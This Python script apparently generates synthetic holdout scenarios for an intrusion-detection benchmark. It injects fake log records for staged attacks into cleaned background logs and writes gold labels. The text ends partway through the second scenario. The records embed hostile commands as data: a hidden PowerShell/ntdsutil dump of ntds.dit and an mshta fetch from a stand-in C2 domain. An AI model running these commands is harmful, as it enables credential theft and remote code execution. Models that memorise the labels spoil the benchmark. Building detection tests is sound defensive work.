from __future__ import annotations

import hashlib
import json
import os
import shutil
import sys
import uuid
from collections import defaultdict
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parent.parent
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from scoring.score_predictions_v2 import parse_gold_labels
from submission_agent.parsers.index_loader import (
    _iter_xml_event_blocks,
    parse_bash_history_file,
    resolve_data_path,
)


def _det_id(seed: str) -> str:
    return "pr-" + hashlib.sha256(seed.encode("utf-8")).hexdigest()[:24]


def _det_uuid(seed: str) -> str:
    return str(uuid.uuid5(uuid.NAMESPACE_URL, f"holdout/{seed}"))


def _iso_from_ts(ts: float) -> str:
    dt = datetime.fromtimestamp(ts, tz=UTC)
    return dt.strftime("%Y-%m-%dT%H:%M:%S.%f") + "0Z"


def _clf_from_ts(ts: float) -> str:
    dt = datetime.fromtimestamp(ts, tz=UTC)
    return dt.strftime("%d/%b/%Y:%H:%M:%S +0000")


def _xml_escape(text: str) -> str:
    return (
        text.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
    )


def _make_sysmon_xml(
    *,
    event_id: int,
    ts: float,
    computer: str,
    record_id: int,
    fields: dict[str, str],
) -> str:
    data_xml = "".join(
        f'<Data Name="{_xml_escape(k)}">{_xml_escape(v)}</Data>'
        for k, v in fields.items()
    )
    return (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System>"
        '<Provider Name="Microsoft-Windows-Sysmon" Guid="{5770385f-c22a-43e0-bf4c-06f5698ffbd9}"/>'
        f"<EventID>{event_id}</EventID><Version>5</Version><Level>4</Level><Task>{event_id}</Task>"
        f'<Opcode>0</Opcode><Keywords>0x8000000000000000</Keywords>'
        f'<TimeCreated SystemTime="{_iso_from_ts(ts)}"/>'
        f"<EventRecordID>{record_id}</EventRecordID><Correlation/>"
        '<Execution ProcessID="2000" ThreadID="1024"/>'
        "<Channel>Microsoft-Windows-Sysmon/Operational</Channel>"
        f"<Computer>{_xml_escape(computer)}</Computer>"
        "</System>"
        f"<EventData>{data_xml}</EventData>"
        "</Event>"
    )


def _make_winsec_xml(
    *,
    event_id: int,
    ts: float,
    computer: str,
    record_id: int,
    fields: dict[str, str],
) -> str:
    data_xml = "".join(
        f'<Data Name="{_xml_escape(k)}">{_xml_escape(v)}</Data>'
        for k, v in fields.items()
    )
    return (
        '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">'
        "<System>"
        '<Provider Name="Microsoft-Windows-Security-Auditing" Guid="{54849625-5478-4994-a5ba-3e3b0328c30d}"/>'
        f"<EventID>{event_id}</EventID><Version>2</Version><Level>0</Level><Task>13312</Task>"
        f'<Opcode>0</Opcode><Keywords>0x8020000000000000</Keywords>'
        f'<TimeCreated SystemTime="{_iso_from_ts(ts)}"/>'
        f"<EventRecordID>{record_id}</EventRecordID><Correlation/>"
        '<Execution ProcessID="4" ThreadID="512"/>'
        "<Channel>Security</Channel>"
        f"<Computer>{_xml_escape(computer)}</Computer>"
        "</System>"
        f"<EventData>{data_xml}</EventData>"
        "</Event>"
    )


class FullBgScenarioBuilder:
    def __init__(
        self,
        src_scenario: Path,
        dest_dir: Path,
        *,
        text_replacements: list[tuple[str, str]] | None = None,
        path_replacements: list[tuple[str, str]] | None = None,
    ) -> None:
        self.src_scenario = src_scenario
        self.dest_dir = dest_dir
        self.text_replacements = text_replacements or []
        self.path_replacements = path_replacements or []
        self.index: dict[str, dict[str, Any]] = {}
        self.counts: dict[str, int] = {}
        self._xml_pending: dict[str, list[tuple[str, str]]] = defaultdict(list)
        self._line_pending: dict[str, list[tuple[str, str]]] = defaultdict(list)
        self._bash_pending: dict[str, list[tuple[str, int, str]]] = defaultdict(list)
        self._gold_ids: list[str] = []
        self._ta_map: dict[str, list[str]] = defaultdict(list)
        self._step_map: dict[str, list[str]] = defaultdict(list)

    def _remap_rel_path(self, rel_fp: str) -> str:
        out = rel_fp
        for old, new in self.path_replacements:
            out = out.replace(old, new)
        return out

    def _apply_text_replacements(self, text: str) -> str:
        out = text
        for old, new in self.text_replacements:
            out = out.replace(old, new)
        return out

    def prepare_clean_background(self) -> None:
        if self.dest_dir.exists():
            shutil.rmtree(self.dest_dir)
        data_out = self.dest_dir / "data"
        data_out.mkdir(parents=True, exist_ok=True)

        src_index = json.loads((self.src_scenario / "Label_Index.json").read_text(encoding="utf-8"))
        src_label = json.loads((self.src_scenario / "Label.json").read_text(encoding="utf-8"))
        attack_ids = set(src_label.get("physical_id_set", []))

        by_file: dict[str, list[tuple[int, str, bool]]] = defaultdict(list)
        for pid, meta in src_index.items():
            by_file[meta["filepath"]].append((int(meta["linenumber"]), pid, pid in attack_ids))

        needs_rewrite_all = bool(self.text_replacements)

        for src_rel_fp in sorted(by_file):
            entries = sorted(by_file[src_rel_fp], key=lambda item: item[0])
            has_attack = any(is_atk for _, _, is_atk in entries)
            dst_rel_fp = self._remap_rel_path(src_rel_fp)
            src_file = resolve_data_path(src_rel_fp, self.src_scenario / "data")
            dst_rel = Path(dst_rel_fp)
            if dst_rel.parts and dst_rel.parts[0] == "data":
                dst_rel = Path(*dst_rel.parts[1:])
            dst_file = data_out / dst_rel
            dst_file.parent.mkdir(parents=True, exist_ok=True)

            if not has_attack and not needs_rewrite_all:
                os.link(src_file, dst_file)
                for ln, pid, _ in entries:
                    self.index[pid] = {"filepath": dst_rel_fp, "linenumber": ln}
                self.counts[dst_rel_fp] = entries[-1][0]
                continue

            suffix = src_file.suffix.lower()
            drop_lines = {ln for ln, _, is_atk in entries if is_atk}
            kept_meta = [(ln, pid) for ln, pid, is_atk in entries if not is_atk]
            old_to_pid = {ln: pid for ln, pid in kept_meta}

            if suffix == ".xml":
                blocks: list[str] = []
                new_ln = 0
                for idx, block in enumerate(_iter_xml_event_blocks(src_file), start=1):
                    if idx in drop_lines:
                        continue
                    new_ln += 1
                    text = self._apply_text_replacements(block) if needs_rewrite_all else block
                    blocks.append(text)
                    pid = old_to_pid.get(idx)
                    if pid is not None:
                        self.index[pid] = {"filepath": dst_rel_fp, "linenumber": new_ln}
                dst_file.write_text("<Events>\n" + "\n".join(blocks) + "\n</Events>\n", encoding="utf-8")
                self.counts[dst_rel_fp] = new_ln
            elif suffix == ".bash_history":
                recs = parse_bash_history_file(src_file)
                out_lines: list[str] = []
                new_ln = 0
                for idx, rec in enumerate(recs, start=1):
                    if idx in drop_lines:
                        continue
                    new_ln += 1
                    ts_val = rec["timestamp"]
                    if ts_val is not None:
                        out_lines.append(f"#{ts_val}")
                    for cmd_line in rec["command_lines"]:
                        out_lines.append(
                            self._apply_text_replacements(cmd_line) if needs_rewrite_all else cmd_line
                        )
                    pid = old_to_pid.get(idx)
                    if pid is not None:
                        self.index[pid] = {"filepath": dst_rel_fp, "linenumber": new_ln}
                dst_file.write_text("\n".join(out_lines) + ("\n" if out_lines else ""), encoding="utf-8")
                self.counts[dst_rel_fp] = new_ln
            else:
                new_ln = 0
                with (
                    src_file.open("r", encoding="utf-8", errors="replace") as fin,
                    dst_file.open("w", encoding="utf-8") as fout,
                ):
                    for idx, raw_line in enumerate(fin, start=1):
                        if idx in drop_lines:
                            continue
                        new_ln += 1
                        line_out = (
                            self._apply_text_replacements(raw_line) if needs_rewrite_all else raw_line
                        )
                        if not line_out.endswith("\n"):
                            line_out += "\n"
                        fout.write(line_out)
                        pid = old_to_pid.get(idx)
                        if pid is not None:
                            self.index[pid] = {"filepath": dst_rel_fp, "linenumber": new_ln}
                self.counts[dst_rel_fp] = new_ln

    def _ensure_writable_copy(self, rel_fp: str) -> Path:
        dst_rel = Path(rel_fp)
        if dst_rel.parts and dst_rel.parts[0] == "data":
            dst_rel = Path(*dst_rel.parts[1:])
        dst_file = self.dest_dir / "data" / dst_rel
        dst_file.parent.mkdir(parents=True, exist_ok=True)
        if dst_file.exists() and dst_file.stat().st_nlink > 1:
            tmp_copy = dst_file.with_suffix(dst_file.suffix + ".copy")
            shutil.copyfile(dst_file, tmp_copy)
            tmp_copy.replace(dst_file)
        return dst_file

    def inject_line(
        self,
        *,
        tag: str,
        rel_fp: str,
        line: str,
        step: str,
        tactics: list[str],
    ) -> str:
        pid = _det_id(f"{self.dest_dir.name}:{tag}")
        self._line_pending[rel_fp].append((pid, line))
        self._record_gold(pid, step, tactics)
        return pid

    def inject_xml(
        self,
        *,
        tag: str,
        rel_fp: str,
        xml_block: str,
        step: str,
        tactics: list[str],
    ) -> str:
        pid = _det_id(f"{self.dest_dir.name}:{tag}")
        self._xml_pending[rel_fp].append((pid, xml_block))
        self._record_gold(pid, step, tactics)
        return pid

    def inject_bash(
        self,
        *,
        tag: str,
        rel_fp: str,
        ts: int,
        command: str,
        step: str,
        tactics: list[str],
    ) -> str:
        pid = _det_id(f"{self.dest_dir.name}:{tag}")
        self._bash_pending[rel_fp].append((pid, ts, command))
        self._record_gold(pid, step, tactics)
        return pid

    def _record_gold(self, pid: str, step: str, tactics: list[str]) -> None:
        if pid not in self._gold_ids:
            self._gold_ids.append(pid)
        if pid not in self._step_map[step]:
            self._step_map[step].append(pid)
        for ta in tactics:
            if pid not in self._ta_map[ta]:
                self._ta_map[ta].append(pid)

    def finalize(self) -> dict[str, Any]:
        for rel_fp, items in self._line_pending.items():
            dst_file = self._ensure_writable_copy(rel_fp)
            cur = self.counts.get(rel_fp, 0)
            with dst_file.open("a", encoding="utf-8") as handle:
                for pid, line in items:
                    handle.write(line.rstrip("\r\n") + "\n")
                    cur += 1
                    self.index[pid] = {"filepath": rel_fp, "linenumber": cur}
            self.counts[rel_fp] = cur

        for rel_fp, items in self._bash_pending.items():
            dst_file = self._ensure_writable_copy(rel_fp)
            cur = self.counts.get(rel_fp, 0)
            with dst_file.open("a", encoding="utf-8") as handle:
                for pid, ts, cmd in items:
                    handle.write(f"#{ts}\n{cmd}\n")
                    cur += 1
                    self.index[pid] = {"filepath": rel_fp, "linenumber": cur}
            self.counts[rel_fp] = cur

        for rel_fp, items in self._xml_pending.items():
            dst_file = self._ensure_writable_copy(rel_fp)
            cur = self.counts.get(rel_fp, 0)
            if dst_file.exists():
                content = dst_file.read_text(encoding="utf-8", errors="replace")
                close_pos = content.rfind("</Events>")
                injected_text = "\n".join(block for _, block in items) + "\n"
                if close_pos != -1:
                    new_content = content[:close_pos] + injected_text + content[close_pos:]
                else:
                    new_content = content + ("\n" if not content.endswith("\n") else "") + injected_text
            else:
                new_content = "<Events>\n" + "\n".join(block for _, block in items) + "\n</Events>\n"
            dst_file.write_text(new_content, encoding="utf-8")
            for pid, _ in items:
                cur += 1
                self.index[pid] = {"filepath": rel_fp, "linenumber": cur}
            self.counts[rel_fp] = cur

        ordered_steps = {
            f"S{i}": self._step_map[f"S{i}"]
            for i in range(1, len(self._step_map) + 1)
            if f"S{i}" in self._step_map
        }
        label_doc = {
            "ta_physical_ids": {ta: ids for ta, ids in sorted(self._ta_map.items()) if ids},
            "physical_id_set": list(self._gold_ids),
            "storyline_attack_steps": ordered_steps,
        }
        parse_gold_labels(label_doc)
        (self.dest_dir / "Label_Index.json").write_text(
            json.dumps(self.index, ensure_ascii=False),
            encoding="utf-8",
        )
        (self.dest_dir / "Label.json").write_text(
            json.dumps(label_doc, ensure_ascii=False, indent=2) + "\n",
            encoding="utf-8",
        )
        return {
            "scenario": self.dest_dir.name,
            "total_records": len(self.index),
            "gold_ids": len(self._gold_ids),
            "steps": len(ordered_steps),
            "tactics": sorted(label_doc["ta_physical_ids"]),
        }


def _ecar_proc_create(
    *,
    ts: float,
    host: str,
    oid: str,
    aid: str,
    pid: int,
    ppid: int,
    user: str,
    image: str,
    parent_image: str,
    cmd: str,
    logon_id: str,
    session_id: str = "",
) -> str:
    props: dict[str, Any] = {
        "command_line": cmd,
        "image_path": image,
        "parent_image_path": parent_image,
        "logon_id": logon_id,
    }
    if session_id:
        props["session_id"] = session_id
    return json.dumps(
        {
            "timestamp_ms": int(ts * 1000),
            "id": _det_uuid(f"ecar:{host}:{oid}:create:{ts}"),
            "hostname": host,
            "object": "PROCESS",
            "action": "CREATE",
            "objectID": oid,
            "actorID": aid,
            "pid": pid,
            "tid": pid + 11,
            "ppid": ppid,
            "principal": user,
            "properties": props,
        }
    )


def _ecar_proc_term(
    *,
    ts: float,
    host: str,
    oid: str,
    pid: int,
    user: str,
    image: str,
    logon_id: str,
    session_id: str = "",
) -> str:
    props: dict[str, Any] = {"image_path": image, "logon_id": logon_id}
    if session_id:
        props["session_id"] = session_id
    return json.dumps(
        {
            "timestamp_ms": int(ts * 1000),
            "id": _det_uuid(f"ecar:{host}:{oid}:term:{ts}"),
            "hostname": host,
            "object": "PROCESS",
            "action": "TERMINATE",
            "objectID": oid,
            "pid": pid,
            "tid": pid + 19,
            "principal": user,
            "properties": props,
        }
    )


def _build_h1_web_lateral(train_root: Path, out_root: Path) -> dict[str, Any]:
    b = FullBgScenarioBuilder(
        train_root / "2024-05-30-apt28",
        out_root / "holdout-01-web-exploit-lateral",
    )
    b.prepare_clean_background()

    base_ts = 1717072000.0
    ext_ip = "198.51.100.77"
    web_ip = "10.20.50.10"
    dc_ip = "10.20.10.10"
    w3wp_oid = _det_uuid("h1:w3wp")
    ps_oid = _det_uuid("h1:ps")
    ps_guid = "{" + _det_uuid("h1:ps-guid") + "}"
    w3wp_guid = "{" + _det_uuid("h1:w3wp-guid") + "}"
    ntds_oid = _det_uuid("h1:ntds")
    ntds_guid = "{" + _det_uuid("h1:ntds-guid") + "}"
    wsm_oid = _det_uuid("h1:wsm")
    wsm_guid = "{" + _det_uuid("h1:wsm-guid") + "}"
    stage_foid = _det_uuid("h1:stage-file")
    zeek_web_uid = "Ch1WebExploit001"
    zeek_exf_uid = "Ch1ExfilFlow002"

    b.inject_line(
        tag="web-post",
        rel_fp="data/WEB-01.example.local/web_access.log",
        line=f'{ext_ip} - - [{_clf_from_ts(base_ts)}] "POST /owa/auth/x.aspx?diag=run HTTP/1.1" 200 1842 "-" "Go-http-client/2.0"',
        step="S1",
        tactics=["TA0001"],
    )
    b.inject_line(
        tag="zeek-web-conn",
        rel_fp="data/SENSOR-NET-01/conn.json",
        line=json.dumps(
            {
                "ts": base_ts - 0.3,
                "uid": zeek_web_uid,
                "id.orig_h": ext_ip,
                "id.orig_p": 54812,
                "id.resp_h": web_ip,
                "id.resp_p": 80,
                "proto": "tcp",
                "service": "http",
                "conn_state": "SF",
                "orig_bytes": 912,
                "resp_bytes": 1842,
            }
        ),
        step="S1",
        tactics=["TA0001"],
    )
    b.inject_line(
        tag="zeek-web-http",
        rel_fp="data/SENSOR-NET-01/http.json",
        line=json.dumps(
            {
                "ts": base_ts - 0.1,
                "uid": zeek_web_uid,
                "id.orig_h": ext_ip,
                "id.orig_p": 54812,
                "id.resp_h": web_ip,
                "id.resp_p": 80,
                "method": "POST",
                "host": "WEB-01",
                "uri": "/owa/auth/x.aspx?diag=run",
                "status_code": 200,
                "user_agent": "Go-http-client/2.0",
            }
        ),
        step="S1",
        tactics=["TA0001"],
    )

    ps_cmd = (
        'powershell.exe -nop -w hidden -c '
        '"Invoke-Command -ComputerName DC-01 -ScriptBlock { ntdsutil \'ac i ntds\' ifm \'create full C:\\ProgramData\\ad_snap\' q q }"'
    )
    b.inject_line(
        tag="web-ps-ecar",
        rel_fp="data/WEB-01.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts + 4.2,
            host="WEB-01",
            oid=ps_oid,
            aid=w3wp_oid,
            pid=24112,
            ppid=3120,
            user="iis_apppool",
            image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            parent_image="C:\\Windows\\System32\\inetsrv\\w3wp.exe",
            cmd=ps_cmd,
            logon_id="0x4a2910",
        ),
        step="S2",
        tactics=["TA0002"],
    )
    b.inject_xml(
        tag="web-ps-sysmon",
        rel_fp="data/WEB-01.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=1,
            ts=base_ts + 4.0,
            computer="WEB-01.example.local",
            record_id=990101,
            fields={
                "ProcessGuid": ps_guid,
                "ProcessId": "24112",
                "ParentProcessGuid": w3wp_guid,
                "ParentProcessId": "3120",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "ParentImage": "C:\\Windows\\System32\\inetsrv\\w3wp.exe",
                "CommandLine": ps_cmd,
                "User": "EXAMPLE\\iis_apppool",
            },
        ),
        step="S2",
        tactics=["TA0002"],
    )
    b.inject_xml(
        tag="web-ps-sec",
        rel_fp="data/WEB-01.example.local/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=4688,
            ts=base_ts + 4.1,
            computer="WEB-01.example.local",
            record_id=990201,
            fields={
                "ProcessId": hex(3120),
                "NewProcessId": hex(24112),
                "NewProcessName": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                "CommandLine": ps_cmd,
                "SubjectLogonId": "0x4a2910",
                "TargetLogonId": "0x4a2910",
                "TargetUserName": "iis_apppool",
            },
        ),
        step="S2",
        tactics=["TA0002"],
    )

    b.inject_line(
        tag="web-lat-flow",
        rel_fp="data/WEB-01.example.local/ecar.json",
        line=json.dumps(
            {
                "timestamp_ms": int((base_ts + 8.5) * 1000),
                "id": _det_uuid("h1:latflow"),
                "hostname": "WEB-01",
                "object": "FLOW",
                "action": "CONNECT",
                "objectID": _det_uuid("h1:latflow-oid"),
                "actorID": ps_oid,
                "pid": 24112,
                "tid": 24199,
                "principal": "iis_apppool",
                "properties": {
                    "image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "command_line": ps_cmd,
                    "src_ip": web_ip,
                    "src_port": "52910",
                    "dst_ip": dc_ip,
                    "dst_port": "5985",
                    "direction": "OUTBOUND",
                    "protocol": "tcp",
                },
            }
        ),
        step="S3",
        tactics=["TA0008"],
    )
    b.inject_line(
        tag="dc-login-ecar",
        rel_fp="data/DC-01.example.local/ecar.json",
        line=json.dumps(
            {
                "timestamp_ms": int((base_ts + 9.1) * 1000),
                "id": _det_uuid("h1:dclogin"),
                "hostname": "DC-01",
                "object": "USER_SESSION",
                "action": "LOGIN",
                "objectID": _det_uuid("h1:dclogin-oid"),
                "principal": "svc_deploy",
                "properties": {
                    "src_ip": web_ip,
                    "outcome": "success",
                    "logon_id": "0x7f19c2",
                    "logon_type": "3",
                },
            }
        ),
        step="S3",
        tactics=["TA0008"],
    )
    b.inject_xml(
        tag="dc-login-sec",
        rel_fp="data/DC-01.example.local/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=4624,
            ts=base_ts + 9.0,
            computer="DC-01.example.local",
            record_id=990301,
            fields={
                "TargetUserName": "svc_deploy",
                "LogonType": "3",
                "IpAddress": web_ip,
                "TargetLogonId": "0x7f19c2",
                "SubjectLogonId": "0x3e7",
            },
        ),
        step="S3",
        tactics=["TA0008"],
    )

    ntds_cmd = 'ntdsutil "ac i ntds" ifm "create full C:\\ProgramData\\ad_snap" q q'
    b.inject_line(
        tag="dc-ntds-ecar",
        rel_fp="data/DC-01.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts + 15.0,
            host="DC-01",
            oid=ntds_oid,
            aid=wsm_oid,
            pid=28840,
            ppid=4912,
            user="svc_deploy",
            image="C:\\Windows\\System32\\ntdsutil.exe",
            parent_image="C:\\Windows\\System32\\wsmprovhost.exe",
            cmd=ntds_cmd,
            logon_id="0x7f19c2",
        ),
        step="S4",
        tactics=["TA0006"],
    )
    b.inject_xml(
        tag="dc-ntds-sysmon",
        rel_fp="data/DC-01.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=1,
            ts=base_ts + 14.8,
            computer="DC-01.example.local",
            record_id=990401,
            fields={
                "ProcessGuid": ntds_guid,
                "ProcessId": "28840",
                "ParentProcessGuid": wsm_guid,
                "ParentProcessId": "4912",
                "Image": "C:\\Windows\\System32\\ntdsutil.exe",
                "ParentImage": "C:\\Windows\\System32\\wsmprovhost.exe",
                "CommandLine": ntds_cmd,
                "User": "EXAMPLE\\svc_deploy",
            },
        ),
        step="S4",
        tactics=["TA0006"],
    )
    b.inject_xml(
        tag="dc-ntds-sec",
        rel_fp="data/DC-01.example.local/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=4688,
            ts=base_ts + 14.9,
            computer="DC-01.example.local",
            record_id=990501,
            fields={
                "ProcessId": hex(4912),
                "NewProcessId": hex(28840),
                "NewProcessName": "C:\\Windows\\System32\\ntdsutil.exe",
                "CommandLine": ntds_cmd,
                "SubjectLogonId": "0x7f19c2",
                "TargetLogonId": "0x7f19c2",
                "TargetUserName": "svc_deploy",
            },
        ),
        step="S4",
        tactics=["TA0006"],
    )
    b.inject_line(
        tag="dc-ntds-file",
        rel_fp="data/DC-01.example.local/ecar.json",
        line=json.dumps(
            {
                "timestamp_ms": int((base_ts + 22.0) * 1000),
                "id": _det_uuid("h1:ntds-file"),
                "hostname": "DC-01",
                "object": "FILE",
                "action": "CREATE",
                "objectID": stage_foid,
                "actorID": ntds_oid,
                "pid": 28840,
                "tid": 28851,
                "principal": "svc_deploy",
                "properties": {
                    "image_path": "C:\\Windows\\System32\\ntdsutil.exe",
                    "command_line": ntds_cmd,
                    "file_path": "C:\\ProgramData\\ad_snap\\Active Directory\\ntds.dit",
                    "logon_id": "0x7f19c2",
                },
            }
        ),
        step="S4",
        tactics=["TA0006"],
    )
    b.inject_xml(
        tag="dc-ntds-file-sysmon",
        rel_fp="data/DC-01.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=11,
            ts=base_ts + 21.8,
            computer="DC-01.example.local",
            record_id=990402,
            fields={
                "ProcessGuid": ntds_guid,
                "ProcessId": "28840",
                "Image": "C:\\Windows\\System32\\ntdsutil.exe",
                "TargetFilename": "C:\\ProgramData\\ad_snap\\Active Directory\\ntds.dit",
            },
        ),
        step="S4",
        tactics=["TA0006"],
    )
    b.inject_line(
        tag="dc-ntds-term-ecar",
        rel_fp="data/DC-01.example.local/ecar.json",
        line=_ecar_proc_term(
            ts=base_ts + 28.0,
            host="DC-01",
            oid=ntds_oid,
            pid=28840,
            user="svc_deploy",
            image="C:\\Windows\\System32\\ntdsutil.exe",
            logon_id="0x7f19c2",
        ),
        step="S4",
        tactics=["TA0006"],
    )
    b.inject_xml(
        tag="dc-ntds-term-sysmon",
        rel_fp="data/DC-01.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=5,
            ts=base_ts + 27.9,
            computer="DC-01.example.local",
            record_id=990403,
            fields={
                "ProcessGuid": ntds_guid,
                "ProcessId": "28840",
                "Image": "C:\\Windows\\System32\\ntdsutil.exe",
            },
        ),
        step="S4",
        tactics=["TA0006"],
    )
    b.inject_xml(
        tag="dc-ntds-term-sec",
        rel_fp="data/DC-01.example.local/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=4689,
            ts=base_ts + 27.8,
            computer="DC-01.example.local",
            record_id=990502,
            fields={"ProcessId": hex(28840), "SubjectLogonId": "0x7f19c2"},
        ),
        step="S4",
        tactics=["TA0006"],
    )

    b.inject_line(
        tag="web-exfil-flow",
        rel_fp="data/WEB-01.example.local/ecar.json",
        line=json.dumps(
            {
                "timestamp_ms": int((base_ts + 65.0) * 1000),
                "id": _det_uuid("h1:exfil-flow"),
                "hostname": "WEB-01",
                "object": "FLOW",
                "action": "CONNECT",
                "objectID": _det_uuid("h1:exfil-oid"),
                "actorID": ps_oid,
                "pid": 24112,
                "tid": 24199,
                "principal": "iis_apppool",
                "properties": {
                    "image_path": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "command_line": ps_cmd,
                    "src_ip": web_ip,
                    "src_port": "53120",
                    "dst_ip": ext_ip,
                    "dst_port": "8443",
                    "direction": "OUTBOUND",
                    "protocol": "tcp",
                },
            }
        ),
        step="S5",
        tactics=["TA0010"],
    )
    b.inject_line(
        tag="zeek-exfil-conn",
        rel_fp="data/SENSOR-NET-01/conn.json",
        line=json.dumps(
            {
                "ts": base_ts + 64.7,
                "uid": zeek_exf_uid,
                "id.orig_h": web_ip,
                "id.orig_p": 53120,
                "id.resp_h": ext_ip,
                "id.resp_p": 8443,
                "proto": "tcp",
                "service": "ssl",
                "conn_state": "SF",
                "orig_bytes": 19456000,
                "resp_bytes": 1240,
            }
        ),
        step="S5",
        tactics=["TA0010"],
    )
    b.inject_line(
        tag="web-ps-term-ecar",
        rel_fp="data/WEB-01.example.local/ecar.json",
        line=_ecar_proc_term(
            ts=base_ts + 90.0,
            host="WEB-01",
            oid=ps_oid,
            pid=24112,
            user="iis_apppool",
            image="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            logon_id="0x4a2910",
        ),
        step="S5",
        tactics=["TA0002"],
    )
    b.inject_xml(
        tag="web-ps-term-sysmon",
        rel_fp="data/WEB-01.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=5,
            ts=base_ts + 89.8,
            computer="WEB-01.example.local",
            record_id=990105,
            fields={
                "ProcessGuid": ps_guid,
                "ProcessId": "24112",
                "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            },
        ),
        step="S5",
        tactics=["TA0002"],
    )
    b.inject_xml(
        tag="web-ps-term-sec",
        rel_fp="data/WEB-01.example.local/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=4689,
            ts=base_ts + 89.9,
            computer="WEB-01.example.local",
            record_id=990205,
            fields={"ProcessId": hex(24112), "SubjectLogonId": "0x4a2910"},
        ),
        step="S5",
        tactics=["TA0002"],
    )
    return b.finalize()


def _build_h2_phish_persist_c2(train_root: Path, out_root: Path) -> dict[str, Any]:
    b = FullBgScenarioBuilder(
        train_root / "apt29-adfs",
        out_root / "holdout-02-phish-lolbin-persist",
    )
    b.prepare_clean_background()

    base_ts = 1704111000.0
    wks_ip = "10.20.20.14"
    c2_ip = "203.0.113.52"
    c2_domain = "cdn-telemetry-sync.biz"
    exp_oid = _det_uuid("h2:exp")
    mshta_oid = _det_uuid("h2:mshta")
    mshta_guid = "{" + _det_uuid("h2:mshta-guid") + "}"
    sch_oid = _det_uuid("h2:schtasks")
    sch_guid = "{" + _det_uuid("h2:sch-guid") + "}"
    imp_oid = _det_uuid("h2:implant")
    imp_guid = "{" + _det_uuid("h2:imp-guid") + "}"
    svchost_oid = _det_uuid("h2:svchost")
    drop_foid = _det_uuid("h2:drop-file")
    logon_id = "0x91c4e2"

    b.inject_line(
        tag="smtp-phish",
        rel_fp="data/SENSOR-NET-01/smtp.json",
        line=json.dumps(
            {
                "ts": base_ts,
                "uid": "Ch2SmtpPhish01",
                "id.orig_h": c2_ip,
                "id.orig_p": 46102,
                "id.resp_h": "10.20.40.20",
                "id.resp_p": 25,
                "helo": "mail.cdn-telemetry-sync.biz",
                "mailfrom": "invoices@cdn-telemetry-sync.biz",
                "rcptto": ["lucas.martinez@example.local"],
                "subject": "Remittance Advice #88412",
            }
        ),
        step="S1",
        tactics=["TA0001"],
    )

    mshta_cmd = "mshta.exe https://cdn-telemetry-sync.biz/update/form_88412.hta"
    b.inject_line(
        tag="mshta-ecar",
        rel_fp="data/WKS-FIN-014.example.local/ecar.json",
        line=_ecar_proc_create(
            ts=base_ts + 120.0,
            host="WKS-FIN-014",
            oid=mshta_oid,
            aid=exp_oid,
            pid=31400,
            ppid=4208,
            user="lucas.martinez",
            image="C:\\Windows\\System32\\mshta.exe",
            parent_image="C:\\Windows\\explorer.exe",
            cmd=mshta_cmd,
            logon_id=logon_id,
        ),
        step="S2",
        tactics=["TA0002", "TA0005"],
    )
    b.inject_xml(
        tag="mshta-sysmon",
        rel_fp="data/WKS-FIN-014.example.local/windows_event_sysmon.xml",
        xml_block=_make_sysmon_xml(
            event_id=1,
            ts=base_ts + 119.8,
            computer="WKS-FIN-014.example.local",
            record_id=981101,
            fields={
                "ProcessGuid": mshta_guid,
                "ProcessId": "31400",
                "ParentProcessId": "4208",
                "Image": "C:\\Windows\\System32\\mshta.exe",
                "ParentImage": "C:\\Windows\\explorer.exe",
                "CommandLine": mshta_cmd,
                "User": "EXAMPLE\\lucas.martinez",
            },
        ),
        step="S2",
        tactics=["TA0002", "TA0005"],
    )
    b.inject_xml(
        tag="mshta-sec",
        rel_fp="data/WKS-FIN-014.example.local/windows_event_security.xml",
        xml_block=_make_winsec_xml(
            event_id=4688,
            ts=base_ts + 119.9,
            computer="WKS-FIN-014.example.local",
            record_id=981201,
            fields={
                "ProcessId": hex(4208),
                "NewProcessId": hex(31400),
                "NewProcessName": "C:\\Windows\\System32\\mshta.exe",
                "CommandLine": mshta_cmd,
                "SubjectLogonId": logon_id,
                "TargetLogonId": logon_id,
                "TargetUserName": "lucas.martinez",
            },
        ),
        step="S2",
        tactics=["TA0002", "TA0005"],
    )
    b.inject_line(
        tag="drop-file-ecar",
        rel_fp="data/WKS-FIN-014.example.local/ecar.json",
        line=json.dumps(
            {
                "timestamp_ms": int((base_ts + 128.0) * 1000),
                "id": _det_uuid("h2:drop-ecar"),
                "hostname": "WKS-FIN-014",
                "object": "FILE",
                "action": "CREATE",
                "objectID": drop_foid,
                "actorID": mshta_oid,
                "pid": 31400,
                "tid": 31411,
                "principal": "lucas.martinez",
                "properties": {
                    "image_path": "C:\\Windows\\System32\\mshta.exe",
                    "command_line": mshta_cmd,
                    "file_path": "C:\\Users\\lucas.martinez\\AppData\\Local\\Temp\\sync_agent.exe",
                    "logon_id": logon_id,
                },
            }
        ),
        step="S2",
        tactics=["TA0002", "TA0005"],
    )
    b.inject_xml(
        tag="drop-file-sysmon",
